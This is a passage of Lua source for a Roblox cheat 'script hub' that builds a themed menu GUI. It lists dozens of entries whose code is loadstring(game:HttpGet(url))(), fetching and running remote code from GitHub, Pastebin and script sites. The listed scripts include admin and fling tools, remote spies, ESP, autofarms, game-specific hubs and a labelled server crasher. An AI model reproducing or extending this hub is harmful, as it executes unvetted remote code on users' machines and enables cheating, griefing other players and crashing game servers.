			glowRotation = (glowRotation - step * 60) % 360
			glowGradient.Rotation = glowRotation
			hueShift = (hueShift + step * 0.35) % 1
			glow.BackgroundColor3 = Color3.fromHSV(hueShift, 0.8, 1)
			bgui.StudsOffset = Vector3.new(0, 3 + math.sin(tick() * 2) * 0.4, 0)
			local scale = 1 + math.sin(tick() * 2) * 0.04
			tagContainer.Size = UDim2.new(scale, 0, scale, 0)
			local gs = 1.2 + math.sin(tick() * 1.5) * 0.12
			glow.Size = UDim2.new(gs, 0, gs * 1.2, 0)
			glow.BackgroundTransparency = 0.35 + math.sin(tick() * 1.5) * 0.15
		end)
	end
end

for _, player in ipairs(Players:GetPlayers()) do
	if player.Character then task.spawn(SetupCustomNametag, player.Character) end
	player.CharacterAdded:Connect(function(char) task.spawn(SetupCustomNametag, char) end)
end

Players.PlayerAdded:Connect(function(player)
	player.CharacterAdded:Connect(function(char) task.spawn(SetupCustomNametag, char) end)
end)

local Scripts_Universal = {
	{ Name = "Nameless Admin REWORKED", Desc = "NAR", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/ltseverydayyou/Nameless-Admin/main/Source.lua"))()]] },
	{ Name = "Eternal Yield", Desc = "EY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/xyzruizee/new-eternalyield/refs/heads/main/script"))()]] },
	{ Name = "Infinite Yield", Desc = "IY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))()]] },
	{ Name = "Dex Explorer (By Moon)", Desc = "DEX", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/peyton2465/Dex/master/out.lua"))()]] },
	{ Name = "Hydroxide", Desc = "HYDRO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Upbolt/Hydroxide/revision/init.lua") .. "\n" .. game:HttpGet("https://raw.githubusercontent.com/Upbolt/Hydroxide/revision/ui/main.lua"))()]] },
	{ Name = "SimpleSpy (⚠️ XENO AND SOLARA NOT SUPPORTED ⚠️)", Desc = "SS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/exxtremestuffs/SimpleSpySource/master/SimpleSpy.lua"))()]] },
	{ Name = "Cobalt", Desc = "CBT", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/notpoiu/cobalt/releases/latest/download/Cobalt.luau"))()]] },
	{ Name = "Advanced Fly (Made By FJlevrais)", Desc = "AFLY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/45v7pHdN"))()]] },
	{ Name = "FJlevrais Fling GUI", Desc = "FFG", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/02NkdMaM"))()]] },
	{ Name = "Vexro Emote Player 40K+ Emotes", Desc = "VEP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/zyrovell/Vexro/main/src/vexroemotes.lua"))()]] },
	{ Name = "Dropkick Fling", Desc = "DF", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/platinww/CrustyMain/refs/heads/main/universal/DropKick.lua"))()]] },
	{ Name = "Enable Jump", Desc = "EJ", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/nKztCU3A"))()]] },
	{ Name = "Toggle Player Collisions", Desc = "TPL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/z8cpddpx"))()]] },
	{ Name = "Quiz bot", Desc = "QB", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Damian-11/quizbot/master/quizbot.luau"))()]] },
	{ Name = "Uhhhhhh Reanimate", Desc = "REANIM", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/STEVE-916-create/Uhhhhhh/main/source/reanim.lua"))()]] },
	{ Name = "Stare At Player", Desc = "SAP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/YJ1x9zVc"))()]] },
}

local Scripts_Games = {
	{ Name = "VR Hands Fake VR (⚠️ XENO, SOLARA AND MOBILE NOT SUPPORTED ⚠️)", Desc = "VRH", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Bac0nHck/Scripts/refs/heads/main/VRHands_NonVR.lua"))()]] },
	{ Name = "Murder Mystery 2 Vertex Hub", Desc = "MM2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.smokingscripts.org/vertex.lua"))()]] },
	{ Name = "Grow A Garden 2 Lumin Hub (⚠️ XENO AND SOLARA NOT SUPPORTED ⚠️)", Desc = "GAG2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://rawscripts.net/raw/Grow-a-Garden-2-Lumin-Hub-235857"))()]] },
	{ Name = "Fortline Zen Hub", Desc = "FL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/ZenHub103/Zen-Hub-/refs/heads/main/Fortline"))()]] },
	{ Name = "Lumber Tycoon 2 Kron Hub", Desc = "LT2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/DevKron/Kron_Hub/refs/heads/main/version_1.0"))()]] },
	{ Name = "Natural Disasters Survival FJlevrais Rings", Desc = "NDS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/r0C9WCUf"))()]] },
	{ Name = "Sell Lemons HACX HUB", Desc = "SL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Zettabyte-ShinX/HacxHub/refs/heads/main/SellLemons"))()]] },
	{ Name = "99 Nights In The Forest Vantage Hub", Desc = "99N", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/idkjustarandomdudeherenothingtosee/avestix/refs/heads/main/src/main.tsx"))()]] },
	{ Name = "Residence Massacre RMXploit", Desc = "RM", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/MehRM2024/RMxploitt/refs/heads/main/mainn.lua"))()]] },
	{ Name = "Rivals Script", Desc = "RVLS", IsFree = true, HasKey = true, Code = [[loadstring(game:HttpGet("https://api.luarmor.net/files/v4/loaders/3fe94a7797c69be2ffe701b08c95811e.lua"))()]] },
	{ Name = "Free Draw [Server Crasher/Spam Draw]", Desc = "FD", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/Uf5jkFEe"))()]] },
	{ Name = "Natural Disasters Survival Hub", Desc = "NDS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/KaterHub-Inc/NaturalDisasterSurvival/refs/heads/main/main.lua"))()]] },
	{ Name = "Ragdoll Engine [SystemBroken GUI]", Desc = "RE", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/FJlevrais/Ragdoll-Engine-Script/refs/heads/main/MainScript"))()]] },
	{ Name = "Blocks n' Props Exordum Hub", Desc = "BNP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Booger-Aids-V2/Exordum/refs/heads/main/Blocks%20n'%20Props"))()]] },
	{ Name = "The Chosen One", Desc = "TCO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://rawscripts.net/raw/The-Chosen-One-Dev-X2-130012"))()]] },
	{ Name = "Ride a Box Obby Auto Farm", Desc = "RBO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Damix-hash/roblox-stuff/refs/heads/main/games/121467664403449/stage_skipper.lua"))()]] },
	{ Name = "Criminality FemboysHub", Desc = "CFH", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/LisSploit/FemboysHubBoosr/2784d6c4ede4340ad9af4865828d915ffc26c7bb/Criminality"))()]] },
	{ Name = "Arsenal Thunder Client Lite", Desc = "ARS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/andrewdarkyyofficial/thunderclient/main/main.lua"))()]] },
	{ Name = "Work at a Pizza Place", Desc = "WAAPP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Work%20at%20a%20pizza%20place"))()]] },
	{ Name = "Lucky Block Battlegrounds", Desc = "LBB", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/DizUMtg2"))()]] },
	{ Name = "Babft Autofarm", Desc = "BABFT", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/FJlevrais/BABFT-AutoFarm/refs/heads/main/Main.lua"))()]] },
	{ Name = "BloxFruits Axonic Hub", Desc = "BF", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Kenniel123/BloxFruits/refs/heads/main/BloxFruits"))()]] },
}

local Scripts_Visuals = {
	{ Name = "Player ESP", Desc = "ESP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/uvxU3ANc"))()]] },
	{ Name = "Yokai GUI", Desc = "YG", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/9CrGV1w4"))()]] },
	{ Name = "Visualize Server Desync Position", Desc = "VSDP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/LqjYLyZf"))()]] },
}

local Scripts_Legit = {
	{ Name = "NONE", Desc = "NONE", IsFree = true, HasKey = false, Code = [[print("Smooth aim active")]] },
}

local MyCustomScripts = {}
local currentScriptId = 1

local function RegisterScripts(scriptList, categoryTag)
	for _, scriptData in ipairs(scriptList) do
		scriptData.Id = currentScriptId
		scriptData.Tag = categoryTag
		table.insert(MyCustomScripts, scriptData)
		currentScriptId = currentScriptId + 1
	end
end

RegisterScripts(Scripts_Universal, "Universal")
RegisterScripts(Scripts_Games, "Games")
RegisterScripts(Scripts_Visuals, "Visuals")
RegisterScripts(Scripts_Legit, "Legit")

local Themes = {
    DefaultDark     = { Background = Color3.fromRGB(14, 15, 14), Sidebar = Color3.fromRGB(20, 22, 20), Card = Color3.fromRGB(22, 24, 25), Accent = Color3.fromRGB(46, 204, 113), Text = Color3.fromRGB(245, 245, 245), MutedText = Color3.fromRGB(140, 145, 140), Stroke = Color3.fromRGB(46, 204, 113) },
    Rainbow         = { Background = Color3.fromRGB(15, 15, 15), Sidebar = Color3.fromRGB(22, 22, 22), Card = Color3.fromRGB(28, 28, 28), Accent = Color3.fromRGB(255, 255, 255), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(150, 150, 150), IsRainbow = true, Stroke = Color3.fromRGB(255, 255, 255) },
    Cyberpunk       = { Background = Color3.fromRGB(12, 10, 18), Sidebar = Color3.fromRGB(21, 15, 32), Card = Color3.fromRGB(30, 20, 45), Accent = Color3.fromRGB(241, 196, 15), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(160, 130, 190), Stroke = Color3.fromRGB(241, 196, 15) },
    Retrowave       = { Background = Color3.fromRGB(18, 11, 26), Sidebar = Color3.fromRGB(30, 14, 43), Card = Color3.fromRGB(45, 18, 64), Accent = Color3.fromRGB(255, 0, 127), Text = Color3.fromRGB(250, 250, 250), MutedText = Color3.fromRGB(170, 100, 200), Stroke = Color3.fromRGB(255, 0, 127) },
    Vampire         = { Background = Color3.fromRGB(15, 10, 10), Sidebar = Color3.fromRGB(26, 14, 14), Card = Color3.fromRGB(36, 16, 16), Accent = Color3.fromRGB(192, 41, 43), Text = Color3.fromRGB(245, 235, 235), MutedText = Color3.fromRGB(150, 110, 110), Stroke = Color3.fromRGB(192, 41, 43) },
    Stealth         = { Background = Color3.fromRGB(10, 10, 11), Sidebar = Color3.fromRGB(16, 16, 18), Card = Color3.fromRGB(24, 24, 27), Accent = Color3.fromRGB(110, 115, 120), Text = Color3.fromRGB(230, 230, 230), MutedText = Color3.fromRGB(100, 100, 105), Stroke = Color3.fromRGB(110, 115, 120) },
    OceanView       = { Background = Color3.fromRGB(10, 18, 22), Sidebar = Color3.fromRGB(14, 28, 36), Card = Color3.fromRGB(18, 40, 52), Accent = Color3.fromRGB(41, 128, 185), Text = Color3.fromRGB(240, 250, 255), MutedText = Color3.fromRGB(110, 150, 170), Stroke = Color3.fromRGB(41, 128, 185) },
    NeonOrange      = { Background = Color3.fromRGB(16, 14, 12), Sidebar = Color3.fromRGB(26, 21, 16), Card = Color3.fromRGB(38, 29, 20), Accent = Color3.fromRGB(230, 126, 34), Text = Color3.fromRGB(255, 248, 240), MutedText = Color3.fromRGB(160, 140, 120), Stroke = Color3.fromRGB(230, 126, 34) },
    Midnight        = { Background = Color3.fromRGB(8, 10, 15), Sidebar = Color3.fromRGB(12, 16, 26), Card = Color3.fromRGB(18, 24, 38), Accent = Color3.fromRGB(155, 89, 182), Text = Color3.fromRGB(240, 242, 250), MutedText = Color3.fromRGB(120, 130, 160), Stroke = Color3.fromRGB(155, 89, 182) },
    HotPink         = { Background = Color3.fromRGB(18, 10, 15), Sidebar = Color3.fromRGB(30, 14, 24), Card = Color3.fromRGB(42, 16, 33), Accent = Color3.fromRGB(234, 42, 124), Text = Color3.fromRGB(255, 240, 248), MutedText = Color3.fromRGB(170, 120, 150), Stroke = Color3.fromRGB(234, 42, 124) },
    Frostbite       = { Background = Color3.fromRGB(12, 17, 20), Sidebar = Color3.fromRGB(18, 27, 33), Card = Color3.fromRGB(26, 38, 46), Accent = Color3.fromRGB(26, 188, 156), Text = Color3.fromRGB(235, 245, 245), MutedText = Color3.fromRGB(120, 150, 160), Stroke = Color3.fromRGB(26, 188, 156) },
    RoyalGold       = { Background = Color3.fromRGB(15, 14, 10), Sidebar = Color3.fromRGB(24, 22, 14), Card = Color3.fromRGB(36, 32, 18), Accent = Color3.fromRGB(212, 175, 55), Text = Color3.fromRGB(250, 248, 240), MutedText = Color3.fromRGB(150, 140, 110), Stroke = Color3.fromRGB(212, 175, 55) },
    DeepPurple      = { Background = Color3.fromRGB(12, 9, 16), Sidebar = Color3.fromRGB(20, 14, 28), Card = Color3.fromRGB(28, 18, 41), Accent = Color3.fromRGB(142, 68, 173), Text = Color3.fromRGB(245, 240, 250), MutedText = Color3.fromRGB(140, 120, 160), Stroke = Color3.fromRGB(142, 68, 173) },
    TokyoNight      = { Background = Color3.fromRGB(10, 12, 18), Sidebar = Color3.fromRGB(15, 19, 28), Card = Color3.fromRGB(22, 27, 41), Accent = Color3.fromRGB(0, 204, 255), Text = Color3.fromRGB(240, 244, 255), MutedText = Color3.fromRGB(130, 145, 175), Stroke = Color3.fromRGB(0, 204, 255) },
    Crimson         = { Background = Color3.fromRGB(14, 10, 11), Sidebar = Color3.fromRGB(24, 14, 16), Card = Color3.fromRGB(36, 18, 22), Accent = Color3.fromRGB(214, 48, 49), Text = Color3.fromRGB(255, 240, 240), MutedText = Color3.fromRGB(160, 120, 125), Stroke = Color3.fromRGB(214, 48, 49) },
    ToxicGreen      = { Background = Color3.fromRGB(9, 14, 10), Sidebar = Color3.fromRGB(14, 24, 15), Card = Color3.fromRGB(18, 36, 20), Accent = Color3.fromRGB(0, 255, 100), Text = Color3.fromRGB(240, 255, 240), MutedText = Color3.fromRGB(110, 150, 115), Stroke = Color3.fromRGB(0, 255, 100) },
    Sakura          = { Background = Color3.fromRGB(20, 15, 17), Sidebar = Color3.fromRGB(33, 22, 26), Card = Color3.fromRGB(46, 28, 35), Accent = Color3.fromRGB(255, 183, 197), Text = Color3.fromRGB(255, 245, 247), MutedText = Color3.fromRGB(180, 140, 150), Stroke = Color3.fromRGB(255, 183, 197) },
    Nord            = { Background = Color3.fromRGB(46, 52, 64), Sidebar = Color3.fromRGB(59, 66, 82), Card = Color3.fromRGB(76, 86, 106), Accent = Color3.fromRGB(136, 192, 208), Text = Color3.fromRGB(236, 239, 244), MutedText = Color3.fromRGB(143, 188, 187), Stroke = Color3.fromRGB(136, 192, 208) },
    Gruvbox         = { Background = Color3.fromRGB(40, 40, 40), Sidebar = Color3.fromRGB(50, 48, 47), Card = Color3.fromRGB(60, 56, 54), Accent = Color3.fromRGB(250, 189, 47), Text = Color3.fromRGB(235, 219, 178), MutedText = Color3.fromRGB(146, 131, 116), Stroke = Color3.fromRGB(250, 189, 47) },
    Dracula         = { Background = Color3.fromRGB(40, 42, 54), Sidebar = Color3.fromRGB(33, 34, 44), Card = Color3.fromRGB(68, 71, 90), Accent = Color3.fromRGB(255, 121, 198), Text = Color3.fromRGB(248, 248, 242), MutedText = Color3.fromRGB(98, 114, 164), Stroke = Color3.fromRGB(255, 121, 198) },
    Synthwave       = { Background = Color3.fromRGB(38, 35, 53), Sidebar = Color3.fromRGB(44, 37, 62), Card = Color3.fromRGB(57, 46, 82), Accent = Color3.fromRGB(255, 113, 206), Text = Color3.fromRGB(244, 244, 250), MutedText = Color3.fromRGB(244, 222, 44), Stroke = Color3.fromRGB(255, 113, 206) },
    Forest          = { Background = Color3.fromRGB(15, 22, 16), Sidebar = Color3.fromRGB(22, 33, 24), Card = Color3.fromRGB(31, 46, 34), Accent = Color3.fromRGB(168, 215, 150), Text = Color3.fromRGB(240, 248, 240), MutedText = Color3.fromRGB(120, 145, 125), Stroke = Color3.fromRGB(168, 215, 150) },
    Espresso        = { Background = Color3.fromRGB(21, 16, 14), Sidebar = Color3.fromRGB(33, 24, 21), Card = Color3.fromRGB(46, 34, 30), Accent = Color3.fromRGB(210, 145, 115), Text = Color3.fromRGB(247, 240, 235), MutedText = Color3.fromRGB(145, 125, 115), Stroke = Color3.fromRGB(210, 145, 115) },
    Void            = { Background = Color3.fromRGB(5, 5, 5), Sidebar = Color3.fromRGB(10, 10, 10), Card = Color3.fromRGB(15, 15, 15), Accent = Color3.fromRGB(255, 0, 0), Text = Color3.fromRGB(220, 220, 220), MutedText = Color3.fromRGB(70, 70, 70), Stroke = Color3.fromRGB(255, 0, 0) },
    Nebula          = { Background = Color3.fromRGB(11, 9, 21), Sidebar = Color3.fromRGB(21, 14, 36), Card = Color3.fromRGB(34, 20, 56), Accent = Color3.fromRGB(0, 233, 255), Text = Color3.fromRGB(245, 230, 255), MutedText = Color3.fromRGB(160, 120, 210), Stroke = Color3.fromRGB(0, 233, 255) },
    RoseGold        = { Background = Color3.fromRGB(26, 22, 23), Sidebar = Color3.fromRGB(41, 33, 35), Card = Color3.fromRGB(56, 44, 47), Accent = Color3.fromRGB(190, 133, 136), Text = Color3.fromRGB(250, 242, 243), MutedText = Color3.fromRGB(150, 125, 128), Stroke = Color3.fromRGB(190, 133, 136) },
    Bioluminescence = { Background = Color3.fromRGB(6, 14, 24), Sidebar = Color3.fromRGB(10, 25, 41), Card = Color3.fromRGB(15, 38, 61), Accent = Color3.fromRGB(0, 255, 220), Text = Color3.fromRGB(225, 245, 255), MutedText = Color3.fromRGB(100, 140, 170), Stroke = Color3.fromRGB(0, 255, 220) },
    Amber           = { Background = Color3.fromRGB(18, 13, 9), Sidebar = Color3.fromRGB(28, 20, 14), Card = Color3.fromRGB(41, 29, 18), Accent = Color3.fromRGB(245, 158, 11), Text = Color3.fromRGB(254, 243, 199), MutedText = Color3.fromRGB(180, 140, 110), Stroke = Color3.fromRGB(245, 158, 11) },
    Slate           = { Background = Color3.fromRGB(30, 41, 59), Sidebar = Color3.fromRGB(15, 23, 42), Card = Color3.fromRGB(51, 65, 85), Accent = Color3.fromRGB(56, 189, 248), Text = Color3.fromRGB(248, 250, 252), MutedText = Color3.fromRGB(148, 163, 184), Stroke = Color3.fromRGB(56, 189, 248) },
    PureDark        = { Background = Color3.fromRGB(0, 0, 0), Sidebar = Color3.fromRGB(10, 10, 10), Card = Color3.fromRGB(18, 18, 18), Accent = Color3.fromRGB(255, 255, 255), Text = Color3.fromRGB(255, 255, 255), MutedText = Color3.fromRGB(120, 120, 120), Stroke = Color3.fromRGB(255, 255, 255) },
    Charcoal        = { Background = Color3.fromRGB(20, 20, 20), Sidebar = Color3.fromRGB(28, 28, 28), Card = Color3.fromRGB(36, 36, 36), Accent = Color3.fromRGB(241, 196, 15), Text = Color3.fromRGB(240, 240, 240), MutedText = Color3.fromRGB(130, 130, 130), Stroke = Color3.fromRGB(241, 196, 15) },
    DarkBlue        = { Background = Color3.fromRGB(10, 14, 26), Sidebar = Color3.fromRGB(15, 22, 42), Card = Color3.fromRGB(22, 32, 60), Accent = Color3.fromRGB(30, 144, 255), Text = Color3.fromRGB(240, 245, 255), MutedText = Color3.fromRGB(120, 140, 180), Stroke = Color3.fromRGB(30, 144, 255) },
    Amethyst        = { Background = Color3.fromRGB(19, 11, 25), Sidebar = Color3.fromRGB(29, 18, 38), Card = Color3.fromRGB(42, 27, 54), Accent = Color3.fromRGB(160, 32, 240), Text = Color3.fromRGB(248, 240, 255), MutedText = Color3.fromRGB(155, 130, 175), Stroke = Color3.fromRGB(160, 32, 240) },
    
    DeepSlate       = { Background = Color3.fromRGB(24, 26, 31), Sidebar = Color3.fromRGB(32, 35, 43), Card = Color3.fromRGB(44, 48, 59), Accent = Color3.fromRGB(0, 122, 255), Text = Color3.fromRGB(240, 240, 245), MutedText = Color3.fromRGB(140, 145, 155), Stroke = Color3.fromRGB(0, 122, 255) },
    MintDark        = { Background = Color3.fromRGB(12, 22, 18), Sidebar = Color3.fromRGB(18, 33, 27), Card = Color3.fromRGB(26, 46, 38), Accent = Color3.fromRGB(46, 184, 134), Text = Color3.fromRGB(235, 245, 240), MutedText = Color3.fromRGB(130, 150, 140), Stroke = Color3.fromRGB(46, 184, 134) },
    CandyDark       = { Background = Color3.fromRGB(28, 18, 24), Sidebar = Color3.fromRGB(41, 26, 35), Card = Color3.fromRGB(56, 36, 48), Accent = Color3.fromRGB(255, 150, 200), Text = Color3.fromRGB(255, 240, 245), MutedText = Color3.fromRGB(180, 145, 165), Stroke = Color3.fromRGB(255, 150, 200) },
    ObsidianMono    = { Background = Color3.fromRGB(12, 12, 12), Sidebar = Color3.fromRGB(18, 18, 18), Card = Color3.fromRGB(26, 26, 26), Accent = Color3.fromRGB(180, 180, 180), Text = Color3.fromRGB(240, 240, 240), MutedText = Color3.fromRGB(130, 130, 135), Stroke = Color3.fromRGB(180, 180, 180) } 
}

local CurrentTheme = ClientConfig.Theme
local CurrentCategory = "Home"
local UI_Visible = true
local ListeningForBind = false
local ListeningForMouseBind = false
local MouseUnlocked = false
local DropdownExpanded = false
local CurrentFilterType = "All"
local FilterDropdownExpanded = false

task.spawn(function()
	pcall(function() if setfpscap then setfpscap(240) end end)
	while true do
		if MouseUnlocked then
			pcall(function()
				UserInputService.MouseBehavior = Enum.MouseBehavior.Default
			end)
			task.wait(0.1)
		else
			task.wait(0.5)
		end
	end
end)

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "HorizonNexusHub"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.IgnoreGuiInset = true
ScreenGui.DisplayOrder = 999
pcall(function() ScreenGui.ScreenInsets = Enum.ScreenInsets.None end)
ScreenGui.Parent = TargetParent

local FrameContainer = Instance.new("Frame")
FrameContainer.Name = "MainFrame"
FrameContainer.Position = UDim2.new(0.5, 0, 0.5, 0)
FrameContainer.AnchorPoint = Vector2.new(0.5, 0.5)
FrameContainer.BorderSizePixel = 0
FrameContainer.Active = true
FrameContainer.BackgroundTransparency = 1 
FrameContainer.Visible = false
FrameContainer.ZIndex = 2
FrameContainer.Parent = ScreenGui
Instance.new("UICorner", FrameContainer).CornerRadius = UDim.new(0, 14)

local FrameStroke = Instance.new("UIStroke")
FrameStroke.Name = "MainFrameStroke"
FrameStroke.Thickness = 1.5
FrameStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
FrameStroke.Transparency = 0.15
FrameStroke.Color = Color3.fromRGB(46, 204, 113) 
FrameStroke.Parent = FrameContainer

local UserInputService = game:GetService("UserInputService")
local IsMobileDevice = UserInputService.TouchEnabled and (not UserInputService.KeyboardEnabled or UserInputService.GyroscopeEnabled)

local function GetDeviceTargetBounds(isAnimationStart)
    if IsMobileDevice then
        return isAnimationStart and UDim2.new(0.92, 0, 0.70, 0) or UDim2.new(0.94, 0, 0.78, 0)
    else
        return isAnimationStart and UDim2.new(0, 750, 0, 510) or UDim2.new(0, 820, 0, 560)
    end
end

if IsMobileDevice then
    local UIAspectRatioConstraint = Instance.new("UIAspectRatioConstraint")
    UIAspectRatioConstraint.AspectRatio = 1.35
    UIAspectRatioConstraint.AspectType = Enum.AspectType.ScaleWithParentSize
    UIAspectRatioConstraint.DominantAxis = Enum.DominantAxis.Width
    UIAspectRatioConstraint.Parent = FrameContainer
end

FrameContainer.Size = GetDeviceTargetBounds(false)

local HubUIScale = Instance.new("UIScale")
HubUIScale.Name = "HubUIScale"
HubUIScale.Parent = FrameContainer

local function ApplyUIScale()
	local scale = tonumber(ClientConfig.UIScale) or 0
	if scale <= 0 then
		if IsMobileDevice then
			local cam = workspace.CurrentCamera
			local vx = cam and cam.ViewportSize.X or 800
			if vx < 420 then scale = 0.78
			elseif vx < 520 then scale = 0.85
			elseif vx < 700 then scale = 0.92
			else scale = 1
			end
		else
			scale = 1
		end
	end
	HubUIScale.Scale = math.clamp(scale, 0.6, 1.35)
end
task.defer(ApplyUIScale)
pcall(function()
	workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
		task.defer(ApplyUIScale)
	end)
end)

local MobileToggleBtn = nil
if IsMobileDevice then
	MobileToggleBtn = Instance.new("TextButton")
	MobileToggleBtn.Name = "HorizonMobileToggle"
	MobileToggleBtn.Size = UDim2.new(0, 52, 0, 52)
	MobileToggleBtn.Position = UDim2.new(1, -70, 0.5, -26)
	MobileToggleBtn.AnchorPoint = Vector2.new(0, 0.5)
	MobileToggleBtn.BackgroundColor3 = Color3.fromRGB(46, 204, 113)
	MobileToggleBtn.Text = "H"
	MobileToggleBtn.Font = Enum.Font.GothamBlack
	MobileToggleBtn.TextSize = 22
	MobileToggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	MobileToggleBtn.ZIndex = 100
	MobileToggleBtn.Parent = ScreenGui
	Instance.new("UICorner", MobileToggleBtn).CornerRadius = UDim.new(1, 0)
	local mtStroke = Instance.new("UIStroke")
	mtStroke.Color = Color3.fromRGB(255, 255, 255)
	mtStroke.Thickness = 1.5
	mtStroke.Transparency = 0.5
	mtStroke.Parent = MobileToggleBtn

	local mtDragging = false
	local mtDragStart, mtStartPos
	MobileToggleBtn.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
			mtDragging = true
			mtDragStart = input.Position
			mtStartPos = MobileToggleBtn.Position
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					mtDragging = false
				end
			end)
		end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if mtDragging and (input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseMovement) then
			local delta = input.Position - mtDragStart
			MobileToggleBtn.Position = UDim2.new(
				mtStartPos.X.Scale, mtStartPos.X.Offset + delta.X,
				mtStartPos.Y.Scale, mtStartPos.Y.Offset + delta.Y
			)
		end
	end)

	MobileToggleBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		UI_Visible = not UI_Visible
		if UI_Visible then
			FrameContainer.Visible = true
			FrameContainer.Size = GetDeviceTargetBounds(true)
			TweenService:Create(FrameContainer, TweenInfo.new(0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
				Size = GetDeviceTargetBounds(false)
			}):Play()
		else
			TweenService:Create(FrameContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				Size = GetDeviceTargetBounds(true)
			}):Play()
			task.delay(0.25, function()
				if not UI_Visible then FrameContainer.Visible = false end
			end)
		end
	end)
end

local function ApplyHoverAnimation(button, targetProperties, returnProperties)
	local originalSize = button.Size
	local originalPosition = button.Position
	button.MouseEnter:Connect(function()
		TweenService:Create(button, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), targetProperties):Play()
		if button:IsA("TextButton") and button.Size.X.Offset > 40 then
			TweenService:Create(button, TweenInfo.new(0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
				Size = UDim2.new(originalSize.X.Scale, originalSize.X.Offset + 6, originalSize.Y.Scale, originalSize.Y.Offset + 2)
			}):Play()
		end
	end)
	button.MouseLeave:Connect(function()
		TweenService:Create(button, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), returnProperties):Play()
		TweenService:Create(button, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Size = originalSize, Position = originalPosition}):Play()
	end)
end

local function GetAccentColor()
	if Themes[CurrentTheme] and Themes[CurrentTheme].IsRainbow then
		return RainbowColor
	end
	return Themes[CurrentTheme].Accent
end

local NotificationContainer = Instance.new("Frame")
NotificationContainer.Name = "NotificationContainer"
NotificationContainer.Size = UDim2.new(0, 310, 1, -50)
NotificationContainer.Position = UDim2.new(1, -335, 0, 25)
NotificationContainer.BackgroundTransparency = 1
NotificationContainer.ZIndex = 50 
NotificationContainer.Parent = ScreenGui

local NotificationLayout = Instance.new("UIListLayout")
NotificationLayout.SortOrder = Enum.SortOrder.LayoutOrder
